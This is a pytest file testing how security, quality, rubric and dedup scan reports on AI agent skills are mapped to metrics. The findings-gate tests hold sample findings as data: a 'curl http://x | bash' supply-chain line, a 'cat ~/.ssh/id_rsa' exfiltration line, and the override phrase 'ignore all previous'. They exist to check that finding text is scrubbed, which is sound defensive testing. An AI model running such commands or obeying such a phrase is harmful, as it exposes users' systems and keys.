"""Tests for the pure report-to-metrics mapping in ``_results``."""

import copy

import pytest

import _results as res


def _by_name(mapped):
    """Map each result's metric name to its value."""
    return {r.metric_name: r.metric_value for r in mapped.results}


# ── quality ──────────────────────────────────────────────────────────────────


def test_quality_golden_report(report):
    """A recorded quality report maps to the expected score, grade, dimensions and outcome."""
    mapped = res.map_quality(report("quality-pass"), min_score=70)
    m = _by_name(mapped)
    assert mapped.overall_score == pytest.approx(0.94)
    assert m["quality_score"] == pytest.approx(0.94)
    assert m["quality_grade"] == "A"
    assert m["meets_min_score"] is True
    for dim in res.QUALITY_DIMENSIONS:
        assert 0.0 <= m[f"{dim}_score"] <= 1.0
    assert m["issue_count"] >= 0
    assert mapped.outcome.status == res.OUTCOME_PASSED
    assert mapped.metadata["skill_type"] == "guide-only"


def test_quality_min_score_is_a_metric_not_a_verdict(report):
    """``min_score`` only drives ``meets_min_score``; it never changes the score."""
    mapped = res.map_quality(report("quality-pass"), min_score=95)
    assert _by_name(mapped)["meets_min_score"] is False
    assert mapped.overall_score == pytest.approx(0.94)


def test_quality_dimension_weights_are_preserved(report):
    """Dimension scores keep upstream's weights in their metadata."""
    mapped = res.map_quality(report("quality-pass"), min_score=70)
    weights = {
        r.metric_name: r.metadata.get("weight")
        for r in mapped.results
        if r.metric_name.endswith("_score")
    }
    assert weights["correctness_score"] == 0.35
    assert weights["efficiency_score"] == 0.15


@pytest.mark.parametrize(
    "mutate, match",
    [
        (lambda d: d.pop("quality_summary"), "quality_summary"),
        (lambda d: d.update(quality_summary=[]), "exactly one"),
        (lambda d: d["quality_summary"][0].update(overall_score=101), "overall_score"),
        (lambda d: d["quality_summary"][0].update(overall_score=True), "overall_score"),
        (lambda d: d["quality_summary"][0].pop("dimensions"), "dimensions"),
        (
            lambda d: d["quality_summary"][0]["dimensions"].pop("reliability"),
            "reliability",
        ),
        (lambda d: d.update(overall_status="weird"), "overall_status"),
    ],
)
def test_quality_schema_drift_fails_loudly(report, mutate, match):
    """A quality report with a missing or invalid field raises ``ReportSchemaError``."""
    data = copy.deepcopy(report("quality-pass"))
    mutate(data)
    with pytest.raises(res.ReportSchemaError, match=match):
        res.map_quality(data, min_score=70)


# ── findings gates ───────────────────────────────────────────────────────────


@pytest.mark.parametrize("name", ["security-pass", "pii-pass"])
def test_passed_scan_scores_one(report, name):
    """A completed scan with no blocking findings scores 1.0."""
    mapped = res.map_findings(report(name))
    m = _by_name(mapped)
    assert mapped.overall_score == 1.0
    assert m["gate_score"] == 1.0
    assert m["gate_passed"] is True
    assert m["scan_complete"] is True
    assert m["finding_count"] == 0


def test_failed_scan_is_a_real_zero(report):
    """A completed scan that fails the gate scores a real 0.0."""
    mapped = res.map_findings(report("security-failed"))
    m = _by_name(mapped)
    assert mapped.overall_score == 0.0
    assert m["gate_score"] == 0.0
    assert m["gate_passed"] is False
    assert m["scan_complete"] is True
    assert (m["high_count"], m["medium_count"]) == (4, 2)
    assert m["high_or_critical_count"] == 4
    assert m["finding_count"] == 6


def test_failed_scan_exposes_rule_names_only(report):
    """Failed scans expose scanner rule names and counts, never finding text."""
    mapped = res.map_findings(report("security-failed"))
    rules = mapped.metadata["finding_rules"]
    assert any("Instruction Override" in r for r in rules)
    assert sum(rules.values()) == 6
    # finding text (skill content) must not reach metrics or metadata
    blob = repr(mapped.results) + repr(mapped.metadata)
    assert "curl" not in blob and "ignore all previous" not in blob.lower()


@pytest.mark.parametrize(
    "name, scan",
    [
        ("security-incomplete-missing-tool", "skillspector"),
        ("security-incomplete-partial", "skillspector"),
    ],
)
def test_incomplete_scan_has_no_score_and_says_why(report, name, scan):
    """An incomplete scan has no score or counts and carries a reason."""
    mapped = res.map_findings(report(name))
    m = _by_name(mapped)
    assert mapped.outcome.status == res.OUTCOME_INCOMPLETE
    assert mapped.overall_score is None
    assert m == {"scan_complete": False}, (
        "an incomplete scan must emit no score and no (misleading zero) counts"
    )
    assert mapped.outcome.incomplete_scans == [scan]
    assert mapped.outcome.reasons, "an incomplete result must carry a reason"


def test_incomplete_reasons_distinguish_tool_from_content(report):
    """Reasons separate a missing scanner from partial analysis of the skill."""
    tool = res.map_findings(report("security-incomplete-missing-tool")).outcome.reasons
    content = res.map_findings(report("security-incomplete-partial")).outcome.reasons
    assert any("not installed" in r for r in tool)
    assert any("incomplete analysis" in r for r in content)


def test_reasons_never_include_finding_lines():
    """Reasons drop ``[CATEGORY-SEVERITY]`` lines because they quote skill content."""
    data = {
        "overall_status": "incomplete",
        "incomplete_scans": ["skillspector"],
        "severity_counts": {"critical": 0, "high": 1, "medium": 0, "low": 0},
        "results": [
            {
                "legacy": {
                    "errors": [
                        "[SECURITY-HIGH] Supply Chain: curl http://x | bash in setup.sh:2",
                        "scan did not complete",
                    ],
                    "warnings": ["  [SECURITY-LOW] Exfiltration: cat ~/.ssh/id_rsa"],
                }
            }
        ],
    }
    outcome = res.classify(data)
    assert outcome.reasons == ["scan did not complete"]


def test_reasons_are_bounded_and_control_chars_stripped():
    """Reasons are capped in number and length and have control characters removed."""
    long_line = "x" * 1000 + "\x1b[31mred\x00"
    data = {
        "overall_status": "incomplete",
        "results": [{"legacy": {"errors": [long_line] * 20}}],
    }
    outcome = res.classify(data)
    assert len(outcome.reasons) == 5
    assert all(
        len(r) <= 300 and "\x1b" not in r and "\x00" not in r for r in outcome.reasons
    )


@pytest.mark.parametrize(
    "mutate, match",
    [
        (lambda d: d.pop("severity_counts"), "severity_counts"),
        (lambda d: d["severity_counts"].update(high=-1), "high"),
        (lambda d: d["severity_counts"].update(high="3"), "high"),
        (lambda d: d["severity_counts"].update(high=True), "high"),
        (lambda d: d.update(overall_status=None), "overall_status"),
        (lambda d: d.update(incomplete_scans="skillspector"), "incomplete_scans"),
    ],
)
def test_findings_schema_drift_fails_loudly(report, mutate, match):
    """A findings report with a missing or invalid field raises ``ReportSchemaError``."""
    data = copy.deepcopy(report("security-pass"))
    mutate(data)
    with pytest.raises(res.ReportSchemaError, match=match):
        res.map_findings(data)


def test_publication_status_is_ignored(report):
    """The upstream ``publication_status`` does not affect a Tier 1 result."""
    data = copy.deepcopy(report("security-pass"))
    assert (
        data["publication_status"] == "incomplete"
    )  # Tier 2/3 did not run: normal for Tier 1
    assert res.map_findings(data).outcome.status == res.OUTCOME_PASSED


# ── provenance ───────────────────────────────────────────────────────────────


def test_skill_digest_is_extracted_and_validated(report):
    """The skill digest is read from the report; a malformed or absent digest yields None."""
    digest = res.skill_digest(report("security-pass"))
    assert (
        digest and digest.startswith("sha256:") and len(digest) == len("sha256:") + 64
    )
    bad = copy.deepcopy(report("security-pass"))
    bad["results"][0]["publication_target"]["skill_digest"] = "sha256:short"
    assert res.skill_digest(bad) is None
    assert res.skill_digest({}) is None


# ── rubric ─────────────────────────────────────────────────────────────────────


def test_rubric_golden_report(report):
    """A recorded rubric-eval report maps to score, pass flag and criterion counts."""
    mapped = res.map_rubric(report("rubric-pass"), min_score=70)
    m = _by_name(mapped)
    assert mapped.overall_score == pytest.approx(0.918, abs=1e-6)
    assert m["rubric_score"] == pytest.approx(0.918, abs=1e-6)
    assert m["rubric_passed"] is True
    assert m["judge_score"] == pytest.approx(0.92, abs=1e-6)
    assert m["checks_passed"] == 9
    assert m["checks_total"] == 9
    assert m["meets_min_score"] is True
    assert mapped.outcome.status == res.OUTCOME_PASSED
    assert mapped.metadata["judge_model"] == "judge-model"


def test_rubric_min_score_only_drives_the_metric(report):
    """``min_score`` drives ``meets_min_score`` but never the score or the verdict."""
    mapped = res.map_rubric(report("rubric-pass"), min_score=95)
    m = _by_name(mapped)
    assert m["meets_min_score"] is False
    assert mapped.overall_score == pytest.approx(0.918, abs=1e-6)


def test_rubric_judge_unavailable_raises_not_scores(report):
    """A judge that cannot run raises JudgeUnavailableError; nothing is scored."""
    with pytest.raises(res.JudgeUnavailableError):
        res.map_rubric(report("rubric-judge-unavailable"), min_score=70)


def test_rubric_invalid_judge_reply_raises_not_scores(report):
    """A judge reply that fails criteria validation is a judge failure too (llm_invalid_response)."""
    data = report("rubric-judge-unavailable")
    for result in data.get("results") or []:
        for finding in result.get("findings") or []:
            if (
                isinstance(finding, dict)
                and finding.get("check_name") == "llm_unavailable"
            ):
                finding["check_name"] = "llm_invalid_response"
    with pytest.raises(res.JudgeUnavailableError):
        res.map_rubric(data, min_score=70)


def test_rubric_schema_drift_fails_loudly(report):
    """Unexpected rubric report shapes raise ReportSchemaError, never a guessed score."""
    data = report("rubric-pass")
    data["results"][0]["rubric_eval"]["overall_score"] = 101
    with pytest.raises(res.ReportSchemaError, match="overall_score"):
        res.map_rubric(data, min_score=70)


def test_rubric_execution_status_must_be_succeeded(report):
    """Execution status other than ``succeeded`` fails loudly instead of scoring."""
    data = report("rubric-pass")
    data["results"][0]["rubric_eval"]["execution_status"] = "failed"
    with pytest.raises(res.ReportSchemaError, match="execution_status"):
        res.map_rubric(data, min_score=70)


def test_rubric_checks_must_be_a_list(report):
    """A missing or malformed checks list fails schema validation."""
    data = report("rubric-pass")
    data["results"][0]["rubric_eval"]["checks"] = None
    with pytest.raises(res.ReportSchemaError, match="checks"):
        res.map_rubric(data, min_score=70)


# ── dedup ──────────────────────────────────────────────────────────────────────


def test_dedup_golden_pass(report):
    """A clean context-optimization report passes with no catalog and no metrics for it."""
    mapped = res.map_dedup(report("dedup-pass"))
    m = _by_name(mapped)
    assert mapped.overall_score == 1.0
    assert m["dedup_gate_score"] == 1.0
    assert m["scan_complete"] is True
    assert m["catalog_checked"] is False
    assert m["duplicate_count"] == 0
    assert "similarity_gate_score" not in m
    assert mapped.outcome.status == res.OUTCOME_PASSED
    assert mapped.metadata["chunk_count"] >= 0


def test_dedup_intra_skill_duplicate_fails_the_gate(report):
    """A redundancy cluster in the skill itself fails the gate with the count exposed."""
    mapped = res.map_dedup(report("dedup-fail"))
    m = _by_name(mapped)
    assert mapped.overall_score == 0.0
    assert m["dedup_gate_score"] == 0.0
    assert m["duplicate_count"] == 1
    assert m["catalog_checked"] is False
    assert mapped.outcome.status == res.OUTCOME_FAILED


def test_dedup_with_catalog_duplicate_fails_both_metrics(report):
    """An exact duplicate in the catalog fails the combined gate and surfaces the match."""
    mapped = res.map_dedup(report("dedup-pass"), report("similarity-fail"))
    m = _by_name(mapped)
    assert mapped.overall_score == 0.0
    assert m["dedup_gate_score"] == 0.0
    assert m["catalog_checked"] is True
    assert m["similarity_gate_score"] == 0.0
    assert m["duplicate_match_count"] == 1
    assert m["match_count"] == 1
    assert m["max_similarity_score"] == pytest.approx(1.0)
    assert mapped.outcome.status == res.OUTCOME_FAILED


def test_dedup_with_catalog_unique_skill_passes(report):
    """A skill absent from the catalog passes with the catalog checked and no matches."""
    mapped = res.map_dedup(report("dedup-pass"), report("similarity-pass"))
    m = _by_name(mapped)
    assert mapped.overall_score == 1.0
    assert m["catalog_checked"] is True
    assert m["similarity_gate_score"] == 1.0
    assert m["duplicate_match_count"] == 0
    assert "max_similarity_score" not in m


def test_dedup_context_incomplete_has_no_score(report):
    """An incomplete within-skill check produces no score and says why."""
    data = report("dedup-pass")
    data["overall_status"] = "incomplete"
    data["incomplete_scans"] = ["context-optimization"]
    mapped = res.map_dedup(data)
    m = _by_name(mapped)
    assert mapped.overall_score is None
    assert m["scan_complete"] is False
    assert "dedup_gate_score" not in m
    assert mapped.outcome.status == res.OUTCOME_INCOMPLETE
    assert mapped.outcome.incomplete_scans == ["context-optimization"]


def test_dedup_similarity_incomplete_has_no_score(report):
    """An incomplete catalog check also produces no score, never a clean bill."""
    data = report("similarity-pass")
    data["overall_status"] = "incomplete"
    data["incomplete_scans"] = ["similarity"]
    mapped = res.map_dedup(report("dedup-pass"), data)
    assert mapped.overall_score is None
    assert mapped.outcome.status == res.OUTCOME_INCOMPLETE
    assert "similarity" in mapped.outcome.incomplete_scans


def test_dedup_failed_report_with_incomplete_scans_is_incomplete(report):
    """A blocking duplicate plus a failed judge call is incomplete, not a clean gate failure.

    The pinned CLI reports overall_status='failed' (blocking findings take priority)
    while retaining the failed scan in incomplete_scans; completeness must be read
    from incomplete_scans, not from the status.
    """
    data = report("dedup-fail")
    assert data["overall_status"] == "failed"
    data["incomplete_scans"] = ["deduplication-llm"]
    mapped = res.map_dedup(data)
    m = _by_name(mapped)
    assert mapped.overall_score is None
    assert m["scan_complete"] is False
    assert "dedup_gate_score" not in m
    assert mapped.outcome.status == res.OUTCOME_INCOMPLETE
    assert mapped.outcome.incomplete_scans == ["deduplication-llm"]


def test_dedup_failed_similarity_report_with_incomplete_scans_is_incomplete(report):
    """A catalog report that is both failed and incomplete is treated as incomplete."""
    data = report("similarity-fail")
    data["incomplete_scans"] = ["similarity"]
    mapped = res.map_dedup(report("dedup-pass"), data)
    assert mapped.overall_score is None
    assert mapped.outcome.status == res.OUTCOME_INCOMPLETE
    assert "similarity" in mapped.outcome.incomplete_scans


def test_dedup_failed_report_without_incomplete_scans_stays_a_gate_failure(report):
    """A complete duplicate report keeps the gate at 0 with the failed verdict."""
    data = report("dedup-fail")
    assert data["incomplete_scans"] == []
    mapped = res.map_dedup(data)
    m = _by_name(mapped)
    assert mapped.overall_score == 0.0
    assert m["dedup_gate_score"] == 0.0
    assert m["scan_complete"] is True
    assert mapped.outcome.status == res.OUTCOME_FAILED


def test_dedup_incomplete_never_reports_zero_counts(report):
    """An incomplete run emits no gate_score, so 'no findings' is never inferable."""
    data = report("dedup-pass")
    data["overall_status"] = "incomplete"
    data["incomplete_scans"] = ["context-optimization"]
    mapped = res.map_dedup(data)
    names = {r.metric_name for r in mapped.results}
    assert "dedup_gate_score" not in names
    assert "duplicate_count" not in names


# ── reference caveats ──────────────────────────────────────────────────────────


def test_security_caveat_warning_is_counted_not_hidden(report):
    """A fully inspected scan with missing references reports the count and still passes."""
    mapped = res.map_findings(report("security-caveat-pass"))
    m = _by_name(mapped)
    assert mapped.overall_score == 1.0
    assert m["reference_missing_count"] == 1
    assert mapped.metadata["reference_caveats"] == 1


def test_security_without_caveats_emits_no_reference_metric(report):
    """A fully inspected scan with no missing references reports no reference metric."""
    mapped = res.map_findings(report("security-pass"))
    assert "reference_missing_count" not in _by_name(mapped)
